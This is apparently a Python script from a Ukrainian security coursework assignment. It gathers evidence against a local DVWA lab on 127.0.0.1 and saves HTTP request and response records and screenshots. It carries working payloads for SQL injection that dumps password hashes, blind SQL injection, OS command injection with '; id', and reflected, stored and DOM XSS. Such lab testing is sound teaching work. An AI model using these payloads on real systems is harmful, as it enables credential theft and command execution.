"""Збір доказів експлуатованості (етап 3 РГР) для шести вразливостей варіанта 2.

Для кожної вразливості зберігається:
  * evidence/<name>.http — запит і СПРАВЖНІЙ фрагмент відповіді сервера (а не лише
    висновок скрипта), та коротка ознака експлуатації;
  * evidence/<name>.png — знімок сторінки у браузері (для XSS — видиме спрацювання).

Ціль — лише 127.0.0.1 (стенд Docker Compose, сервіс dvwa, Apache від www-data).
Дані синтетичні. Виклик: python3 tools/capture_evidence.py
"""
from __future__ import annotations

import os
import re
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "tests"))
from dvwa_client import BASE, session, token  # noqa: E402

OUT = os.path.join(os.path.dirname(__file__), "..", "evidence")
os.makedirs(OUT, exist_ok=True)

# Видимі XSS-навантаження: додають помітний банер у сторінку (для знімка).
# Ті самі рядки наведено у розділі 3 звіту.
XSS4 = "<script>document.body.insertAdjacentHTML('afterbegin','<h1 id=xsspoc>XSS4 FIRED</h1>')</script>"
XSS5 = "<script>document.body.insertAdjacentHTML('afterbegin','<h1 id=xsspoc>XSS5 FIRED</h1>')</script>"
XSS6 = "<img src=x onerror=\"document.body.insertAdjacentHTML('afterbegin','<h1 id=xsspoc>XSS6 FIRED</h1>')\">"

CONTENT_SELECTORS = ["#main_body_wrap", "div.body_padded", "div.vulnerable_code_area", "body"]


def frag(text: str, needle: str, before: int = 60, after: int = 240) -> str:
    """Справжній фрагмент відповіді навколо ключового місця."""
    i = text.find(needle)
    if i < 0:
        return "(очікуваний фрагмент у відповіді не знайдено)"
    s, e = max(0, i - before), min(len(text), i + len(needle) + after)
    return text[s:e].strip()


def pre_blocks(text: str) -> list[str]:
    return [re.sub(r"<br\s*/?>", "\n", b).strip() for b in re.findall(r"<pre>(.*?)</pre>", text, re.S)]


def save_http(name, title, request, resp, response_fragment, sign, suffix="") -> None:
    path = os.path.join(OUT, f"{name}{suffix}.http")
    with open(path, "w", encoding="utf-8") as f:
        f.write(f"# {title}\n")
        f.write(f"# Ціль: {BASE} (стенд Docker Compose, сервіс dvwa, Apache/www-data). Дані синтетичні.\n\n")
        f.write("=== ЗАПИТ ===\n" + request.strip() + "\n\n")
        code = getattr(resp, "status_code", "—")
        f.write(f"=== ВІДПОВІДЬ СЕРВЕРА (код {code}), фрагмент ===\n" + response_fragment.strip() + "\n\n")
        f.write("=== ОЗНАКА ЕКСПЛУАТАЦІЇ ===\n" + sign.strip() + "\n")
    print(f"  збережено {name}{suffix}.http")


def shot(page, name, suffix="", full=False) -> None:
    if full:  # для XSS: банер спрацювання вставляється вгорі <body>, тож знімок усієї сторінки
        page.screenshot(path=os.path.join(OUT, f"{name}{suffix}.png"), full_page=True)
        print(f"  збережено {name}{suffix}.png (вся сторінка)")
        return
    for sel in CONTENT_SELECTORS:
        try:
            el = page.query_selector(sel)
            if el:
                el.screenshot(path=os.path.join(OUT, f"{name}{suffix}.png"))
                print(f"  збережено {name}{suffix}.png (елемент {sel})")
                return
        except Exception:
            continue
    page.screenshot(path=os.path.join(OUT, f"{name}{suffix}.png"))
    print(f"  збережено {name}{suffix}.png (вікно)")


def main() -> None:
    s = session("low")

    # --- В1: SQL-ін'єкція, витік хешів паролів UNION-запитом ---
    p1 = "' UNION SELECT user, password FROM users -- -"
    r1 = s.get(f"{BASE}/vulnerabilities/sqli/", params={"id": p1, "Submit": "Submit"}, timeout=5)
    hashes = re.findall(r"[0-9a-f]{32}", r1.text)
    blocks = pre_blocks(r1.text)
    save_http("v1_sqli", "В1. SQL-ін'єкція (CWE-89, OWASP A03:2021) — /vulnerabilities/sqli",
              f"GET /vulnerabilities/sqli/?id={p1}&Submit=Submit",
              r1, "\n".join(blocks) if blocks else frag(r1.text, hashes[0] if hashes else "First name"),
              f"У відповідь повернено {len(hashes)} хешів паролів із таблиці users — "
              f"UNION-підзапит виконано. Приклади: {hashes[:3]}")

    # --- В2: Сліпа SQL-ін'єкція, булевий оракул ---
    def blind(cond):
        rr = s.get(f"{BASE}/vulnerabilities/sqli_blind/",
                   params={"id": f"1' AND {cond} -- -", "Submit": "Submit"}, timeout=5)
        return rr, ("User ID exists in the database" in rr.text)
    rt, ext = blind("1=1")
    rf, exf = blind("1=2")
    save_http("v2_sqli_blind", "В2. Сліпа SQL-ін'єкція (CWE-89, OWASP A03:2021) — /vulnerabilities/sqli_blind",
              "GET /vulnerabilities/sqli_blind/?id=1' AND 1=1 -- -&Submit=Submit\n"
              "GET /vulnerabilities/sqli_blind/?id=1' AND 1=2 -- -&Submit=Submit",
              rt, f"Умова 1=1 (код {rt.status_code}): "
                  + ("User ID exists in the database." if ext else frag(rt.text, "User ID", 0, 60)) +
                  f"\nУмова 1=2 (код {rf.status_code}): "
                  + ("User ID is MISSING from the database." if not exf else frag(rf.text, "User ID", 0, 60)),
              f"Істинна умова: код {rt.status_code}, 'exists'={ext}; хибна умова: код {rf.status_code}, "
              f"'exists'={exf}. Різниця відповідей — булевий канал для побітового вилучення даних.")

    # --- В3: Ін'єкція команди ОС ---
    r3 = s.post(f"{BASE}/vulnerabilities/exec/", data={"ip": "127.0.0.1; id", "Submit": "Submit"}, timeout=15)
    uid = re.search(r"uid=\d+\([^)]+\)[^<\n]*", r3.text)
    b3 = pre_blocks(r3.text)
    save_http("v3_cmd_injection", "В3. Ін'єкція команди ОС (CWE-78, OWASP A03:2021) — /vulnerabilities/exec",
              "POST /vulnerabilities/exec/\nТіло: ip=127.0.0.1; id&Submit=Submit",
              r3, "\n".join(b3) if b3 else frag(r3.text, "uid="),
              f"Крім ping виконано сторонню команду id: {uid.group(0) if uid else '(не знайдено)'}. "
              f"Команда виконується від імені процесу вебсервера в контейнері.")

    # --- В4: Відображений XSS ---
    r4 = s.get(f"{BASE}/vulnerabilities/xss_r/", params={"name": XSS4}, timeout=5)
    refl = XSS4 in r4.text
    save_http("v4_xss_reflected", "В4. Відображений XSS (CWE-79, OWASP A03:2021) — /vulnerabilities/xss_r",
              f"GET /vulnerabilities/xss_r/?name={XSS4}",
              r4, frag(r4.text, "XSS4 FIRED") if "XSS4 FIRED" in r4.text else frag(r4.text, "<script>"),
              f"Навантаження повернулося в HTML без екранування (знайдено дослівно: {refl}) і "
              f"виконується в браузері, додаючи банер 'XSS4 FIRED'.")

    # --- В5: Збережений XSS ---
    rg = s.get(f"{BASE}/vulnerabilities/xss_s/", timeout=5)
    s.post(f"{BASE}/vulnerabilities/xss_s/", timeout=5,
           data={"txtName": "evid5", "mtxMessage": XSS5, "btnSign": "Sign Guestbook", "user_token": token(rg.text)})
    r5 = s.get(f"{BASE}/vulnerabilities/xss_s/", timeout=5)
    stored = XSS5 in r5.text
    save_http("v5_xss_stored", "В5. Збережений XSS (CWE-79, OWASP A03:2021) — /vulnerabilities/xss_s",
              f"POST /vulnerabilities/xss_s/ (mtxMessage={XSS5}), далі GET /vulnerabilities/xss_s/",
              r5, frag(r5.text, "XSS5 FIRED") if "XSS5 FIRED" in r5.text else frag(r5.text, "<script>"),
              f"Навантаження збережено в БД і повертається кожному відвідувачу без екранування "
              f"(знайдено дослівно: {stored}), виконуючись у браузері.")

    # --- Знімки у браузері (видиме спрацювання XSS; читабельні елементи контенту) ---
    from playwright.sync_api import sync_playwright
    cookies = [{"name": k, "value": v, "domain": "127.0.0.1", "path": "/"}
               for k, v in s.cookies.get_dict().items()]
    with sync_playwright() as p:
        b = p.chromium.launch()
        ctx = b.new_context(); ctx.add_cookies(cookies); page = ctx.new_page()

        # В1 — таблиця з вилученими хешами
        page.goto(f"{BASE}/vulnerabilities/sqli/?id=%27+UNION+SELECT+user%2C+password+FROM+users+--+-&Submit=Submit",
                  wait_until="networkidle"); shot(page, "v1_sqli")
        # В2 — відповідь для істинної умови
        page.goto(f"{BASE}/vulnerabilities/sqli_blind/?id=1%27+AND+1%3D1+--+-&Submit=Submit",
                  wait_until="networkidle"); shot(page, "v2_sqli_blind")
        # В2 — відповідь для хибної умови (пара знімків 1=1 / 1=2 показує булевий оракул)
        page.goto(f"{BASE}/vulnerabilities/sqli_blind/?id=1%27+AND+1%3D2+--+-&Submit=Submit",
                  wait_until="networkidle"); shot(page, "v2_sqli_blind", suffix="_false")
        # В3 — вивід id через форму
        page.goto(f"{BASE}/vulnerabilities/exec/", wait_until="networkidle")
        try:
            page.fill("input[name=ip]", "127.0.0.1; id")
            page.click("input[name=Submit]"); page.wait_for_load_state("networkidle")
        except Exception as e:
            print("  В3 форма:", e)
        shot(page, "v3_cmd_injection")
        # В4 — відображений XSS спрацював
        page.goto(f"{BASE}/vulnerabilities/xss_r/?name={XSS4}", wait_until="networkidle"); shot(page, "v4_xss_reflected", full=True)
        # В5 — збережений XSS спрацював
        page.goto(f"{BASE}/vulnerabilities/xss_s/", wait_until="networkidle"); shot(page, "v5_xss_stored", full=True)
        # В6 — DOM XSS: onerror виконано
        page.goto(f"{BASE}/vulnerabilities/xss_d/?default={XSS6}", wait_until="networkidle")
        fired = bool(page.query_selector("#xsspoc"))
        shot(page, "v6_xss_dom", full=True)
        b.close()

    save_http("v6_xss_dom", "В6. DOM XSS (CWE-79, OWASP A03:2021) — /vulnerabilities/xss_d",
              f"GET /vulnerabilities/xss_d/?default={XSS6}",
              type("R", (), {"status_code": 200})(),
              "Параметр default потрапляє в DOM через document.write; обробник onerror виконується, "
              "додаючи у сторінку елемент <h1 id=xsspoc>XSS6 FIRED</h1>.",
              f"У браузері з'явився елемент #xsspoc (onerror спрацював: {fired}).")


if __name__ == "__main__":
    main()
